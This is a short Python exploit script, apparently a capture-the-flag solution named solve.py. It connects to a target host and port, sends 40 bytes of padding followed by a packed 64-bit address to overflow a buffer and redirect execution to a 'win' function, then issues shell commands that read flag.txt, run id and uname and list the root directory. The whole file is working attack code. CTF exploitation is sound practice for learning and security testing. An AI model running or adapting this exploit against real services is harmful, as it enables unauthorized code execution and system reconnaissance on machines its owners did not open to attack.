#!/usr/bin/env python3
"""usage: solve.py HOST PORT WIN_ADDR_HEX"""
import socket, struct, sys, time

host, port, win = sys.argv[1], int(sys.argv[2]), int(sys.argv[3], 16)

def recv_until(s, token):
    data = b""
    while token not in data:
        chunk = s.recv(4096)
        if not chunk:
            raise SystemExit(f"closed early: {data!r}")
        data += chunk
    return data

with socket.create_connection((host, port), timeout=15) as s:
    recv_until(s, b"name?\n")
    s.sendall(b"A" * 40 + struct.pack("<Q", win))
    time.sleep(1)
    s.sendall(b"cat flag.txt; id; uname -m; ls /; echo DONE\n")
    print(recv_until(s, b"DONE\n").decode(errors="replace"))
